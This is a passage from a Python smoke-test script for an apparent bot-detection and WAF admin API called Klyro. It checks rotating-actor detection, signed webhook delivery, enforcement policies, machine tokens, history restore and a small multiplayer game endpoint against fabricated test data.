                "score, verdict, action, mode, created_at, updated_at) "
                "VALUES(?, 'GET', '/test-ua-smoke', 'Klyro-Test/1.0', '', '[]', 99, 'bot', "
                "'block', 'enforce', ?, ?)",
                ("smoke-test-ua-ip", now_iso, now_iso),
            )
            admin_db.execute(
                "INSERT INTO edge_requests(ip_hash, method, page_path, user_agent, agent, flags, "
                "score, verdict, action, mode, created_at, updated_at) "
                "VALUES(?, 'GET', '/low-risk-smoke', 'LowRiskClient/1.0', '', '[]', 40, 'suspicious', "
                "'monitor', 'monitor', ?, ?)",
                ("smoke-lowrisk-ip", now_iso, now_iso),
            )
            admin_db.commit()

        def find_rotating_actor():
            status, body = request(base, "/api/v1/admin/actors?slice=rotating&limit=200", token=tokens[0])
            if status != 200:
                return None
            for item in body["actors"]:
                if item["distinctIpCount"] < 5:
                    continue
                status, detail = request(base, "/api/v1/admin/actors/" + item["id"], token=tokens[0])
                if status == 200 and any(ua["userAgent"] == "RotatingScraper/1.0" for ua in detail["userAgents"]):
                    return detail
            return None

        actor = wait_for(find_rotating_actor, message="confirmed rotating actor")
        assert actor["confirmedRotating"] is True and actor["ready"] is True, actor
        assert actor["aggregateThreat"] >= 60 and actor["distinctIpCount"] >= 5, actor
        assert actor["kind"] == "fingerprint" and actor["verified"] is False, actor
        assert actor["ja4"] == "ja4_smoke_rot" and actor["network"] == "198.51.100.0/24", actor
        assert len(actor["ipFootprint"]) >= 5, actor
        assert all(item["ipHash"].startswith("smoke-rot-ip-") for item in actor["ipFootprint"]), actor["ipFootprint"]
        assert any(item["userAgent"] == "RotatingScraper/1.0" for item in actor["userAgents"]), actor
        actor_id = actor["id"]

        def rotating_runs_ready():
            status, body = request(base, "/api/v1/admin/response-actions/runs?trigger=confirmed_rotating_actor&limit=100", token=tokens[0])
            if status != 200:
                return None
            runs = body["runs"]
            found = {}
            for run in runs:
                if run["actionId"] != rotating_action_id or run["actorId"] != actor_id:
                    continue
                if run["actionType"] == "webhook" and run["outcome"] == "delivered":
                    found["webhook"] = run
                if run["actionType"] == "block_actor":
                    found["block_actor"] = run
                if run["actionType"] == "block_ip":
                    found["block_ip"] = run
                if run["actionType"] == "email":
                    found["email"] = run
            if len(found) == 4:
                return found
            return None

        rotating_runs = wait_for(rotating_runs_ready, message="rotating actor action runs")
        assert rotating_runs["block_actor"]["outcome"] == "withheld", rotating_runs["block_actor"]
        assert "calibrated" in rotating_runs["block_actor"]["detail"], rotating_runs["block_actor"]
        assert rotating_runs["block_ip"]["outcome"] == "withheld", rotating_runs["block_ip"]
        assert "smoke-rot-ip-" in rotating_runs["block_ip"]["detail"], rotating_runs["block_ip"]
        assert rotating_runs["email"]["outcome"] == "recorded", rotating_runs["email"]
        assert "outbox" in rotating_runs["email"]["detail"], rotating_runs["email"]
        assert rotating_runs["webhook"]["event"] == "rotating_actor_confirmed", rotating_runs["webhook"]
        assert rotating_runs["webhook"]["actorHandle"] == actor["handle"], rotating_runs["webhook"]
        rotating_event = wait_for(lambda: next(iter(received_events("/rotating")), None), message="rotating webhook")
        payload = rotating_event["json"]
        assert payload["event"] == "rotating_actor_confirmed", payload
        assert payload["actor_id"] == actor_id, payload
        assert payload["organization_id"] == overview["organizationId"], payload
        assert payload["ja4"] == "ja4_smoke_rot", payload
        assert payload["distinct_ip_count"] >= 5, payload
        assert payload["aggregate_threat"] == actor["aggregateThreat"], payload
        assert payload["detection_count"] == actor["detectionCount"], payload
        headers = rotating_event["headers"]
        assert headers["x-klyro-event"] == "rotating_actor_confirmed", headers
        assert headers["x-klyro-delivery"] == rotating_runs["webhook"]["deliveryId"], headers
        expected_signature = "sha256=" + hmac.new(rotating_secret.encode(), rotating_event["raw"], hashlib.sha256).hexdigest()
        assert headers["x-klyro-signature"] == expected_signature, headers
        with sqlite3.connect(os.path.join(data_dir, "test.sqlite")) as admin_db:
            outbox = admin_db.execute(
                "SELECT COUNT(*) FROM email_outbox WHERE recipient = 'security@example.com' AND status = 'recorded'"
            ).fetchone()[0]
            assert outbox == 1, outbox

        def composite_rule():
            status, body = request(base, "/api/v1/admin/enforcement", token=tokens[0])
            if status != 200:
                return None
            rule = next((item for item in body["rules"] if item["actorId"] == actor_id), None)
            if not rule:
                return None
            return body, rule

        body, rule = wait_for(composite_rule, message="monitor composite rule")
        assert body["mode"] == "monitor", body["mode"]
        assert rule["status"] == "would_enforce" and rule["integrationId"] == cf["id"], rule
        assert rule["ja4"] == "ja4_smoke_rot" and rule["signature"] == "ja4_smoke_rot and 198.51.100.0/24", rule
        assert all(item["integrationId"] == cf["id"] for item in body["rules"]), body["rules"]

        status, saved = request(base, "/api/v1/admin/enforcement/mode", "PUT", {"mode": "enforce"}, tokens[0])
        assert status == 200 and saved["mode"] == "enforce", (status, saved)
        def rule_with_status(wanted):
            result = composite_rule()
            if result and result[1]["status"] == wanted:
                return result
            return None
        body, rule = wait_for(lambda: rule_with_status("withheld"), message="withheld composite rule in enforce mode")
        assert "Bot Management" in rule["reason"], rule

        status, updated_cf = request(base, "/api/v1/admin/waf-integrations/" + str(cf["id"]), "PUT", {
            "provider": "cloudflare", "name": "Smoke Cloudflare", "target": "smoke.example.com",
            "zone_id": "zone-smoke", "account_id": "acct-smoke", "action": "block",
            "ip_block_duration_hours": 24, "bot_management": True,
        }, tokens[0])
        assert status == 200 and updated_cf["botManagement"] is True, (status, updated_cf)
        body, rule = wait_for(lambda: rule_with_status("active"), message="active composite rule")
        assert body["counts"]["armedActors"] >= 1 and body["counts"]["activeRules"] >= 1, body["counts"]
        status, armed_actors = request(base, "/api/v1/admin/actors?slice=armed&limit=200", token=tokens[0])
        assert status == 200 and any(item["id"] == actor_id and item["armed"] is True for item in armed_actors["actors"]), (status, armed_actors)
        status, armed_detail = request(base, "/api/v1/admin/actors/" + actor_id, token=tokens[0])
        assert status == 200 and armed_detail["armed"] is True and armed_detail["enforcement"]["armed"] is True, (status, armed_detail)
        assert armed_detail["status"] == "armed", armed_detail

        # High-risk detection trigger: webhook delivered, block withheld, test user agents skipped.
        def high_risk_runs_ready():
            status, body = request(base, "/api/v1/admin/response-actions/runs?trigger=high_risk_detection&limit=100", token=tokens[0])
            if status != 200:
                return None
            runs = [run for run in body["runs"] if run["actionId"] == high_action["id"]]
            webhook_run = next((run for run in runs if run["actionType"] == "webhook" and run["outcome"] == "delivered" and run["unifiedScore"] == 96), None)
            block_run = next((run for run in runs if run["actionType"] == "block_ip" and run["unifiedScore"] == 96), None)
            if webhook_run and block_run:
                return webhook_run, block_run
            return None

        high_webhook_run, high_block_run = wait_for(high_risk_runs_ready, message="high risk detection runs")
        assert high_webhook_run["targetId"].startswith("edge:") and high_webhook_run["detectionSource"] == "edge", high_webhook_run
        assert high_webhook_run["ip"] == "smoke-highrisk-ip" and high_webhook_run["ja4"] == "ja4_smoke_high", high_webhook_run
        assert high_block_run["outcome"] == "withheld" and "calibrated" in high_block_run["detail"], high_block_run
        detection_event = wait_for(
            lambda: next((event for event in received_events("/detection")
                          if event["json"].get("detection_id") == high_webhook_run["targetId"]), None),
            message="detection webhook",
        )
        payload = detection_event["json"]
        assert payload["event"] == "detection", payload
        assert payload["detection_id"] == high_webhook_run["targetId"], payload
        assert payload["organization_id"] == overview["organizationId"], payload
        assert payload["ip"] == "smoke-highrisk-ip" and payload["ja4"] == "ja4_smoke_high", payload
        assert payload["unified_score"] == 96, payload
        headers = detection_event["headers"]
        assert headers["x-klyro-event"] == "detection", headers
        expected_signature = "sha256=" + hmac.new(high_secret.encode(), detection_event["raw"], hashlib.sha256).hexdigest()
        assert headers["x-klyro-signature"] == expected_signature, headers
        time.sleep(1.5)
        status, runs_body = request(base, "/api/v1/admin/response-actions/runs?limit=200", token=tokens[0])
        assert status == 200, (status, runs_body)
        with sqlite3.connect(os.path.join(data_dir, "test.sqlite")) as admin_db:
            test_ids = [row[0] for row in admin_db.execute(
                "SELECT id FROM edge_requests WHERE ip_hash IN ('smoke-test-ua-ip', 'smoke-lowrisk-ip')"
            ).fetchall()]
        assert test_ids, "expected skipped edge rows"
        skipped_targets = {"edge:" + str(item) for item in test_ids}
        assert all(run["targetId"] not in skipped_targets for run in runs_body["runs"]), runs_body["runs"][:5]
        status, _ = request(base, "/api/v1/admin/response-actions/runs?outcome=exploded", token=tokens[0])
        assert status == 400, status
        status, _ = request(base, "/api/v1/admin/response-actions/runs?trigger=nope", token=tokens[0])
        assert status == 400, status

        # Policy: routes, grades, allowlist, machine tokens, and unscoped paths.
        status, policy = request(base, "/api/v1/admin/enforcement/policy", token=tokens[0])
        assert status == 200, (status, policy)
        assert [grade["value"] for grade in policy["grades"]] == ["any_valid_token", "human_likely", "attested_human"], policy["grades"]
        assert policy["routes"] == [], policy["routes"]
        status, route_a = request(base, "/api/v1/admin/enforcement/routes", "POST",
                                  {"pattern": "/smoke-private/*", "min_trust": "human_likely"}, tokens[0])
        assert status == 201 and route_a["minTrust"] == "human_likely", (status, route_a)
        status, duplicate = request(base, "/api/v1/admin/enforcement/routes", "POST",
                                    {"pattern": "/smoke-private/*", "min_trust": "any_valid_token"}, tokens[0])
        assert status == 409, (status, duplicate)
        status, _ = request(base, "/api/v1/admin/enforcement/routes", "POST", {"pattern": "no-slash"}, tokens[0])
        assert status == 400, status
        status, _ = request(base, "/api/v1/admin/enforcement/routes", "POST",
                            {"pattern": "/smoke-bad/*", "min_trust": "robot"}, tokens[0])
        assert status == 400, status
        status, route_b = request(base, "/api/v1/admin/enforcement/routes", "POST",
                                  {"pattern": "/smoke-checkout/*", "min_trust": "any_valid_token"}, tokens[0])
        assert status == 201, (status, route_b)
        status, changed = request(base, "/api/v1/admin/enforcement/routes/" + str(route_b["id"]), "PATCH",
                                  {"min_trust": "attested_human"}, tokens[0])
        assert status == 200 and changed["minTrust"] == "attested_human", (status, changed)
        status, policy = request(base, "/api/v1/admin/enforcement/policy", token=tokens[0])
        assert status == 200, (status, policy)
        by_pattern = {item["pattern"]: item for item in policy["routes"]}
        assert by_pattern["/smoke-private/*"]["minTrust"] == "human_likely", by_pattern
        assert by_pattern["/smoke-checkout/*"]["minTrust"] == "attested_human", by_pattern
        assert all(item["path"] != "/smoke-private/*" for item in policy["unscopedPaths"]), policy["unscopedPaths"]
        status, allow = request(base, "/api/v1/admin/enforcement/policy/allowlist", "PUT",
                                {"agentExceptions": ["search"]}, tokens[0])
        assert status == 200 and allow["agentExceptions"] == ["search"], (status, allow)
        status, _ = request(base, "/api/v1/admin/enforcement/policy/allowlist", "PUT",
                            {"agentExceptions": ["not-a-category"]}, tokens[0])
        assert status == 400, status
        status, policy = request(base, "/api/v1/admin/enforcement/policy", token=tokens[0])
        categories = {item["value"]: item for item in policy["tokenless"]["agentCategories"]}
        assert categories["search"]["enabled"] is True, categories.get("search")
        status, token_body = request(base, "/api/v1/admin/enforcement/machine-tokens", "POST",
                                     {"name": "Smoke partner"}, tokens[0])
        assert status == 201 and token_body["token"].startswith("klyro_svc_"), (status, token_body)
        status, _ = request(base, "/api/v1/admin/enforcement/machine-tokens", "POST", {"name": ""}, tokens[0])
        assert status == 400, status
        status, policy = request(base, "/api/v1/admin/enforcement/policy", token=tokens[0])
        machine = next((item for item in policy["tokenless"]["machineTokens"] if item["id"] == token_body["id"]), None)
        assert machine and machine["prefix"] == token_body["prefix"] and machine["revokedAt"] == "", machine
        status, revoked = request(base, "/api/v1/admin/enforcement/machine-tokens/" + str(token_body["id"]), "DELETE", token=tokens[0])
        assert status == 200 and revoked["revoked"] is True, (status, revoked)
        status, policy = request(base, "/api/v1/admin/enforcement/policy", token=tokens[0])
        machine = next(item for item in policy["tokenless"]["machineTokens"] if item["id"] == token_body["id"])
        assert machine["revokedAt"] != "", machine
        status, _ = request(base, "/api/v1/admin/enforcement/machine-tokens/999999", "DELETE", token=tokens[0])
        assert status == 404, status

        # History, restore, and undo.
        status, history = request(base, "/api/v1/admin/enforcement/history?kind=all&period=30d", token=tokens[0])
        assert status == 200 and history["totalAll"] > 0 and history["items"], (status, history)
        status, mode_history = request(base, "/api/v1/admin/enforcement/history?kind=mode&period=7d", token=tokens[0])
        assert status == 200 and mode_history["items"], (status, mode_history)
        assert all(item["kind"] == "mode" for item in mode_history["items"]), mode_history["items"]
        mode_change = next(item for item in mode_history["items"] if item["summary"] == "Changed enforcement mode from monitor to enforce")
        assert mode_change["restorable"] is True, mode_change
        status, route_history = request(base, "/api/v1/admin/enforcement/history?kind=route&period=7d", token=tokens[0])
        assert status == 200, (status, route_history)
        grade_change = next(item for item in route_history["items"]
                            if "/smoke-checkout/*" in item["summary"] and item["restorable"] is True)
        status, restored = request(base, "/api/v1/admin/enforcement/history/" + str(grade_change["id"]) + "/restore", "POST", {}, tokens[0])
        assert status == 200 and restored["restored"] is True, (status, restored)
        status, policy = request(base, "/api/v1/admin/enforcement/policy", token=tokens[0])
        by_pattern = {item["pattern"]: item for item in policy["routes"]}
        assert by_pattern["/smoke-checkout/*"]["minTrust"] == "any_valid_token", by_pattern
        status, restored = request(base, "/api/v1/admin/enforcement/history/" + str(mode_change["id"]) + "/restore", "POST", {}, tokens[0])
        assert status == 200 and restored["policy"]["mode"] == "monitor", (status, restored)
        status, overview = request(base, "/api/v1/admin/enforcement", token=tokens[0])
        assert status == 200 and overview["mode"] == "monitor", (status, overview)
        status, restore_history = request(base, "/api/v1/admin/enforcement/history?kind=restore&period=7d", token=tokens[0])
        assert status == 200 and restore_history["items"], (status, restore_history)
        undo_entry = restore_history["items"][0]
        assert undo_entry["restorable"] is True, undo_entry
        status, undone = request(base, "/api/v1/admin/enforcement/history/" + str(undo_entry["id"]) + "/restore", "POST", {}, tokens[0])
        assert status == 200 and undone["policy"]["mode"] == "enforce", (status, undone)
        status, _ = request(base, "/api/v1/admin/enforcement/history/999999/restore", "POST", {}, tokens[0])
        assert status == 404, status
        status, _ = request(base, "/api/v1/admin/enforcement/history?kind=bogus", token=tokens[0])
        assert status == 400, status
        status, _ = request(base, "/api/v1/admin/enforcement/history?period=eternity", token=tokens[0])
        assert status == 400, status

        # Actors filters and error paths.
        status, returning = request(base, "/api/v1/admin/actors?slice=returning&limit=200", token=tokens[0])
        assert status == 200 and all(item["detectionCount"] > 1 for item in returning["actors"]), (status, returning)
        status, _ = request(base, "/api/v1/admin/actors?slice=bogus", token=tokens[0])
        assert status == 400, status
        status, _ = request(base, "/api/v1/admin/actors/does-not-exist", token=tokens[0])
        assert status == 404, status

        status, game = request(
            base, "/api/v1/games", "POST",
            {"name": "Multiplayer smoke test", "description": "", "maxPlayers": 4},
            tokens[0],
        )
        assert status == 201, (status, game)
        game_id = game["id"]

        for index, token in enumerate(tokens):
            status, joined = request(
                base, f"/api/v1/games/{game_id}/join", "POST", {}, token
            )
            assert status == 200 and len(joined["players"]) == index + 1, (status, joined)

        status, snapshot = request(
            base, f"/api/v1/games/{game_id}/sync", "POST",
            {"x": 12.5, "y": 2, "z": -4, "yaw": 1.25}, tokens[0],
        )
        assert status == 200, (status, snapshot)
        player = next(player for player in snapshot["players"]
                      if player["userId"] == user_ids[0])
        assert player["x"] == 12.5 and player["y"] == 2, player

        status, _ = request(
            base, f"/api/v1/games/{game_id}/leave", "POST", {}, tokens[1]
        )
        assert status == 200, status
        status, snapshot = request(
            base, f"/api/v1/games/{game_id}/sync", "POST",
            {"x": 13, "y": 2, "z": -4, "yaw": 1.25}, tokens[0],
        )
        assert status == 200 and len(snapshot["players"]) == 1, (status, snapshot)
    finally:
        process.terminate()
        try:
            process.wait(timeout=5)
        except subprocess.TimeoutExpired:
            process.kill()
            process.wait(timeout=5)
